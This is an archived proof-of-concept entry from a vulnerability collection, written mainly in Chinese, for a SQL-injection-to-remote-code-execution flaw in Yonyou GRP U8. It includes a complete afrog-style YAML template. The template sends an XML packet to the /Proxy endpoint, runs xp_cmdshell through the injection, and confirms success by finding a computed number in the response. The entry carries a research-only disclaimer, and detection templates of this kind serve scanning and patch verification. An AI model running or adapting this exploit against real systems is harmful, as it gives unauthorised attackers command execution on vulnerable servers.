---
title: 'yonyou-grp-u8-sqli-to-rce: Yonyou Grp U8 sqli to rce'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Yonyou Grp U8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-sqli-to-rce.yaml
biupoc_url: https://poc.biu.life/ti/NOrkT_3LvPyzESoZJQwU_9i9se6oj8l5nuwZokEI63XRvSdMsTGTfHAPYX7bEfWCxUksh2sfHctHHHt-AbqbwvdObgJd
references:
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/yonyou-grp-u8-sqli-to-rce.yml
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://cve.imfht.com/intel/583269?lang=en
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://www.hedysx.com/2684.html
- https://www.tencentcloud.com/document/product/627/38435
- https://cve.imfht.com/poc_detail/02e981d4bbdf7d8a36f67d6f7de5b48e2ce8dd50
- https://www.fortinet.com/blog/threat-research/multiple-malware-campaigns-target-vmware-vulnerability
---

# yonyou-grp-u8-sqli-to-rce: Yonyou Grp U8 sqli to rce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NOrkT_3LvPyzESoZJQwU_9i9se6oj8l5nuwZokEI63XRvSdMsTGTfHAPYX7bEfWCxUksh2sfHctHHHt-AbqbwvdObgJd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yonyou Grp U8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

yonyou-grp-u8-sqli-to-rce

## PoC

```yaml
id: yonyou-grp-u8-sqli-to-rce

info:
    name: Yonyou Grp U8 sqli to rce
    author: MrP01ntSun(https://github.com/MrPointSun)
    severity: high
    description: yonyou-grp-u8-sqli-to-rce
    reference:
        - https://www.hackbug.net/archives/111.html

set:
    r1: randomInt(1000, 9999)
    r2: randomInt(1000, 9999)
rules:
    r0:
        request:
            method: POST
            path: /Proxy
            body: |
                cVer=9.8.0&dp=<?xml version="1.0" encoding="GB2312"?><R9PACKET version="1"><DATAFORMAT>XML</DATAFORMAT><R9FUNCTION><NAME>AS_DataRequest</NAME><PARAMS><PARAM><NAME>ProviderName</NAME><DATA format="text">DataSetProviderData</DATA></PARAM><PARAM><NAME>Data</NAME><DATA format="text">exec xp_cmdshell 'set/A {{r1}}*{{r2}}'</DATA></PARAM></PARAMS></R9FUNCTION></R9PACKET>
        expression: response.status == 200 && response.body.bcontains(bytes(string(r1 * r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-grp-u8-sqli-to-rce-yonyou-grp-u8-sqli-to-rce.yaml`](../../pocs/2025/2025_yonyou-grp-u8-sqli-to-rce-yonyou-grp-u8-sqli-to-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-grp-u8-sqli-to-rce.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/yonyou-grp-u8-sqli-to-rce.yml
- https://dev.to/sharon_42e16b8da44dabde6d/cve-alert-sql-injection-in-yonyou-grp-u8-patch-now-1kcc
- https://cve.imfht.com/intel/583269?lang=en
- https://s4e.io/tools/yonyou-u8-grp-sql-injection-detection-scanner
- https://www.hedysx.com/2684.html
- https://www.tencentcloud.com/document/product/627/38435
- https://cve.imfht.com/poc_detail/02e981d4bbdf7d8a36f67d6f7de5b48e2ce8dd50
- https://www.fortinet.com/blog/threat-research/multiple-malware-campaigns-target-vmware-vulnerability
